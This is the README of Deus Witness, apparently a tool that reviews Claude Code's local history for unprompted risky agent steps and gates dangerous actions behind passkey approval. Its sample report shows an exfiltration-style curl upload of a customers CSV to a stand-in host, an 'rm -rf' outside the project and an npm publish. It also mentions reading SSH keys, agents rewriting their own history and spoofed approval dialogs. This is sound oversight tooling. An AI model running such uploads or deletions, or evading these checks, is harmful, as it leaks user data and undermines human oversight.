# Deus Witness

[![PyPI](https://img.shields.io/pypi/v/deus-witness)](https://pypi.org/project/deus-witness/) [![License: Apache-2.0](https://img.shields.io/badge/license-Apache--2.0-blue)](LICENSE) [![Releases](https://img.shields.io/github/v/release/sipkigroup/witness)](https://github.com/sipkigroup/witness/releases)

<!-- review-top -->
You gave Claude Code a task and stepped away. If it deleted files outside the project, sent data out, published something or changed something in the cloud, `git diff` may not show it. This command looks for that:

```
uvx deus-witness review
```

<p align="center"><img src="https://raw.githubusercontent.com/sipkigroup/witness/main/docs/img/review/review.gif" width="410" alt="Example, made-up history. In a terminal, uvx deus-witness review prints a finding: Deleted files outside the project. $ rm -rf /Users/test/backups/2025 Once, on 20 December 2026 at 10:02. Then the line to copy, to be asked next time, is highlighted: uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'"></p>

It reads the history Claude Code already keeps on your computer and shows what the agent did without asking you that looks most important to it: at most three steps, one of each kind, sometimes none. Small or unclear steps are only counted. It makes mistakes. No account. Without [uv](https://docs.astral.sh/uv/): `pipx run deus-witness review` (Python 3.10+). Needs version 0.2.128 or newer.

Real output, on a made-up history:

```
Deus Witness review
Claude Code on this computer, last 30 days: 1 session, 17 tool calls.
Nothing was sent.

Done without asking you, up to three that look most important:
"Without asking" means that Claude Code showed no permission prompt. You may
have asked for the step, or said yes to it, in the chat.

1. Deleted files outside the project
   $ rm -rf /Users/test/backups/2025
   Once, on 20 December 2026 at 10:02.
   Why it may matter: the project's git history has no copy of them, so it
   cannot bring them back.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'
   It asks before every rm in that project, harmless ones too.

2. Published or pushed something
   $ NPM_TOKEN=[masked] npm publish --access public
   Once, on 20 December 2026 at 10:06.
   Why it may matter: others may already have a copy, so taking it back may not
   undo it.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(npm publish:*)' --project '/Users/test/proj'

3. Sent data off this computer
   $ curl -s -X POST -H 'Authorization: [masked]' -F file=@data/customers.csv
     https://collect.example.net/upload?token=[masked]
   Once, on 20 December 2026 at 10:04.
   Why it may matter: once it is sent, you cannot call it back. Check what was
   in it and who runs that address.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(curl:*)' --project '/Users/test/proj'
   It asks before every curl in that project, harmless ones too.

Keep in mind
- This is an estimate, made on your computer by lists inside this program. It
  does not know every form of a command: it can miss something important and
  show something that is not.
- It reads what the history holds, and does not see what scripts, MCP tools or
  the agent's own code did inside.
- It trusts Claude Code's history, and the agent can rewrite those files.

Wrong, or missed something? Tell us:
https://github.com/sipkigroup/witness/issues (public) or
https://t.me/DeusWitnessBot?start=help-review (support bot). Do not paste the
whole report: a secret this command did not recognise may be in it.
```

It looks at the last 30 days, which is what Claude Code keeps by default; `--days 7` looks at one week, `--all` lists every step of the kinds it found, not only three, `--counts` prints numbers only, `--json` gives the report as JSON, with those steps. After the first run no network is needed: `uvx --offline deus-witness review`.

### It runs on your computer and sends nothing

`review` opens no network connection. It does not use your Claude login or token and makes no requests to Claude. The first run downloads the package and what it depends on from PyPI; that is `uvx`, before `review` starts. To check, run it once, then again with the network forbidden (macOS). The report is the same:

```
sandbox-exec -p '(version 1)(allow default)(deny network*)' uvx --offline deus-witness review
```

The code: [`review.py`](https://github.com/sipkigroup/witness/blob/main/python/deus_witness/review.py). The package also installs `httpx`, a network library, for the hosted service further down; `review` and `ask-next-time` do not load it.

### What it cannot do

- **Claude Code on macOS and Linux.** Checked while it was being built on Ubuntu 24.04 (arm64) and 26.04 (x86-64) with Python 3.10 and 3.13, and in Debian 12, Fedora 45 and Arch containers: on made-up histories the report was the same as on macOS. Windows is not supported: there the command prints no report and says so. If Claude Code runs inside WSL, run the command there: Windows and each WSL system keep separate histories. WSL is not tested. Other agents are not read.
- **It makes mistakes.** It sorts commands with lists and patterns inside the program, so it can miss something important and show something that is not. Measured on 186 public Claude Code sessions from 152 developers: of the 148 findings it showed, 110 were important, 13 debatable and 25 noise. It missed 22 of the 121 important kinds. The sessions were labelled before the run by an AI, not by a person. On 106 public reports of harm by Claude Code where the command is known, it put 48 among its findings and named 7 more below them; 51 it did not show. We built those histories from the reports ourselves, 35 of them from Windows, where the command prints no report, and added databases and git after seeing what it had missed. It missed most often harm inside scripts that were run, deletes whose path the command does not name, and deletes inside the project. If it was wrong for you, please [open an issue](https://github.com/sipkigroup/witness/issues) and say where.
- **What it misses, for example:** a script that was already in your project: of `make deploy` or `npm run release` it only says that it cannot judge them, and `python3 tools/sync.py` it does not mention, whatever the script deleted or sent; what an external tool (MCP) really did: it reads the tool's name, the names of its fields and a few values that say what kind of step it was (a query, an address, a recipient, the name of an inner tool); it prints none of these values; less common forms: files moved away or overwritten (`mv`, `rsync --delete`), data piped into `ssh`, a folder deleted from inside a container, an unknown package run by `npx` or `uvx`, keys printed by `cat ~/.ssh/*`; a step the agent erased from the history, or marked there as approved by you.
- **One computer, one user.** It reads the history of the person who runs it, on that computer. It does not collect a report for a team.
- **About 30 days back.** Claude Code deletes older sessions by default (`cleanupPeriodDays`).
- **"Without asking" means that Claude Code showed no permission prompt.** You may have asked for the step, or said yes to it, in the chat. This comes from a field that Claude Code does not document. Where the field is missing, the report says `not known whether you were asked`.
- **It trusts the history.** The agent can rewrite those files.
- **It hides the passwords and keys it recognises in everything it prints.** To judge a command it reads it as it is, in memory, on your computer. The report shows commands and folder names, your user name among them: read it before you paste it anywhere, or share `--counts`.
- **It reports.** It does not block or undo anything.

### To be asked next time

Where a rule can catch the step, the finding ends with an `ask-next-time` line; where none can (`echo ... >> ~/.zshrc`, for example), it says that no ask rule is offered. The line adds one `ask` rule to that project's `.claude/settings.local.json` (backup first, `--dry-run` shows the change), and Claude Code then asks in the terminal. No account and no server here either. A rule is not a sandbox: `Bash(curl:*)` does not catch an upload made from Python. And it is wide: it asks before every `curl` in that project, harmless ones too.

More: https://witness.sipkigroup.com/review.html
<!-- /review-top -->

## The hosted service: be asked before such a step, also when you are away (this part uses our server)

**Auto mode decides what is safe. Deus Witness proves a human said yes to the dangerous part - and to exactly that.**

<p align="center"><img src="docs/img/question.png" width="300" alt="Deus Witness question on a phone: Your agent wants to send the file notes.txt to paste.example. Its contents would leave this computer for good. High risk. The command. Allow once, Allow this from now on, Deny"></p>

Claude Code works on its own. The steps that can't be undone need your Touch ID: publishing, sending data out, a program outside the
sandbox, a file that starts itself later, an irreversible change in your project. You see the exact command in your browser and
answer with one passkey touch; until you answer, the step does not run. The answer is a signed receipt anyone can check
offline, without us.

## Install (one line)

Paste it in a terminal, in any folder (macOS or Linux; on Windows use WSL; needs Claude Code 2.1.295+):

```
/bin/bash -c "$(curl -fsSL https://witness.sipkigroup.com/go)"
```

If Claude Code asks about terminal setup on first start, choose 2 (later).

It installs [uv](https://docs.astral.sh/uv/) if you have none (no sudo), adds the Witness plugin to Claude Code, makes a free trial
account (no sign-up form; two passkey touches on the page it opens) and turns on Claude Code's sandbox with a backup of your settings.
No trial question. Pasted in a project folder, it does not start Claude Code: open it there as usual afterwards.
Pasted in the home folder, it opens Claude Code by itself in the folder where you last used it (or in a new ~/witness-trial).
The page shows Installed, Connected, then Active after the first call that goes through Witness. Your rules cover that one folder;
another folder is added with one touch.
Until both touches are done, only Claude Code's own reads of files that hold no secrets run; every other step, shell commands
included, does not run: it waits up to 120 s for your touches, then it is refused as "no passkey yet" (`TRIAL_NOT_CLAIMED`) and the
link to that page. Your rules last 30 days; when they end, every step of the agent, reads too, is refused until you run
`uvx --from deus-witness deus-witness try` in a terminal in the project folder and touch your passkey (each refusal says so).
The script is 88 lines, read it first if you like: <https://witness.sipkigroup.com/go>.

With uv already: `uvx deus-witness start`. Claude Code already open: `/plugin marketplace add sipkigroup/witness`,
`/plugin install deus-witness@sipkigroup`, `/deus-witness:try`. On a server or over SSH (no browser there):
`uvx --from deus-witness deus-witness try` in your own terminal prints the link. Fewer questions: `/deus-witness:quiet`
([quiet mode](docs/quiet-mode.md)). All install details: [docs/install.md](docs/install.md).

Is the hosted witness up? Status page (kept off our server): <https://sipkigroup.github.io/witness-server/>.

## Using Dictator? (Claude Code from Telegram)
Dictator cannot add plugins from a chat, so set Witness up once on the Mac, in Terminal, in the project folder you give Dictator:
```
cd ~/your-project && /bin/bash -c "$(curl -fsSL https://witness.sipkigroup.com/go)" go --no-launch
```
A page opens on the Mac: press the button and touch Touch ID twice, then press "Turn on notifications in this browser" there (if it says notifications are blocked, allow them for the site, or open the page on your phone). After that, write tasks to Dictator in Telegram as usual: a risky step waits for your touch, and until you answer, the agent tells Dictator it is waiting. Another project folder later: `cd` there and run `uvx --from deus-witness deus-witness try` (one touch).

## What you will see

One screen: what the agent wants to do, what it can harm, the exact command, three buttons - Allow once, Allow this from now on
(narrow: this project, with an end date, revocable), Deny. Everything technical sits under "Details".

## How it differs

- **Next to auto mode, not against it.** Claude Code's auto mode and sandbox decide the everyday calls; in quiet mode Deus Witness asks
  only for a closed list of reasons and refuses nine kinds of step outright, never asking (among them reading a private key, `rm -rf`
  of your home, download-into-shell, force-push).
- **Proof, not an approve button.** Unlike a plain approve button, your passkey signs the hash of the
  screen you were shown and the hash of the exact arguments. A dialog the agent rewords or fakes (Lies-in-the-Loop, Loopjacking)
  cannot get your signature on another command.
- **Checked without us.** Receipts are verified offline by verifiers written from the [spec](spec/) (JavaScript, Swift, Python). The
  hosted witness anchors new ledger checkpoints every 30 minutes (OpenTimestamps) and publishes a signed checkpoint of all these
  batches at `https://witness.sipkigroup.com/checkpoint`, which it stamps once a day outside our servers (OpenTimestamps and
  FreeTSA), so a rewritten history can be caught.

Our own measurement, not independent, in quiet mode: 0 questions in a replay of 1,626 recorded Claude Code actions (acceptEdits mode,
Dec 16, 2026, repeated Dec 18 for client 0.2.118, not yet repeated for 0.2.128, which the install line now installs); 0 of 432 labeled dangerous calls and 0 of 38 attack probes let through. What these numbers do and do not show: [docs/measured.md](docs/measured.md).

## Honest limits of the hosted witness

- **Early (0.x).** No outside users, audits or deployments yet; the spec is a draft specification in `spec/`, not submitted to the IETF.
- **Fail closed.** If the witness is unreachable, every call except a read of a non-secret project file is refused. Switch Deus Witness
  off on purpose: `claude plugin disable deus-witness@sipkigroup`.
- **Data leaves your machine.** The tool input as given (the full command line, file paths, the text being written or replaced), your
  working, project, home and temp directory paths (`$HOME`, so your user name), the Claude Code session id, file hashes and masked
  settings go to the hosted witness (Sipki LLC) or to one you run yourself; the plugin's `uvx` downloads the client from PyPI. When a
  call becomes a question to you, your last request (cut to 200 characters, secrets masked), the project folder name and the first
  line of its README go with it (`DEUS_WITNESS_TASK=off`: only a hash of the request). The rest of your conversation is not sent.
  Every field: [docs/data.md](docs/data.md).
- **Trial account:** A quick start account without a passkey is erased after 7 days if your hook never calls; an account in use is kept: it is erased only after 90 days with no call from your hook and no sign-in, and with a passkey you get a push 14 days before. Right after you make an account Deus Witness offers recovery codes.
- **Few questions only in quiet mode.** Without it Deus Witness asks about most commands. Quiet mode is Claude Code's own sandbox, which
  the install line turns on. It needs Claude Code's strict sandbox: macOS; Linux and WSL2 after
  `sudo apt install bubblewrap socat` (tested live on Ubuntu 24.04 and WSL2). Quiet mode is not supported inside a container: there
  Deus Witness still judges every call, but asks about most commands.

## Turn it off / remove it

Off for now: `claude plugin disable deus-witness@sipkigroup` in your own terminal, then restart Claude Code (back on: `enable`).
Remove it all with one command, in your own terminal: `uvx deus-witness uninstall` (`deus-witness uninstall` if you installed it with pip). It asks you to type yes, puts the sandbox settings back from your backup and removes the plugin and its marketplace; the agent key stays unless you add `--forget-key`.
The agent cannot do this for you: Deus Witness refuses it like any change to its own settings. By hand instead: [undo quiet mode](docs/quiet-mode.md#undo), then
`claude plugin uninstall deus-witness@sipkigroup` and `claude plugin marketplace remove sipkigroup`. Full list of what stays on disk: [docs/install.md](docs/install.md#remove).

## Approve releases from GitHub Actions

A separate Action: your workflow waits until a person on your list approves the exact files with a passkey, then publishes.
[sipkigroup/release-approval](https://github.com/sipkigroup/release-approval)

## More

- How open is your Claude Code now? No account, nothing sent: `uvx deus-witness audit` in your project folder (grade A-F).
- [Install details, trial, SSH, existing account, CI](docs/install.md) · [Quiet mode, Linux, WSL2](docs/quiet-mode.md) ·
  [What leaves your machine](docs/data.md) · [What we measured](docs/measured.md) · [The plugin](plugins/deus-witness/README.md)
- [What is in this repo, SDKs, MCP proxy, other languages](docs/repo.md) · [Verify an evidence pack](docs/verify.md) ·
  [What the witness sees](docs/coverage-public.md) · [Teams](docs/teams.md) · [Recovery](docs/recovery.md) · [Anchors](docs/anchors.md)
- Vulnerabilities: [`SECURITY.md`](SECURITY.md) (support@sipkigroup.com); bypass reports are the most valuable thing you can send.
  Contributions: [`CONTRIBUTING.md`](CONTRIBUTING.md).
- Apache License 2.0 ([`LICENSE`](LICENSE), [`NOTICE`](NOTICE)). Copyright 2026 Sipki LLC.
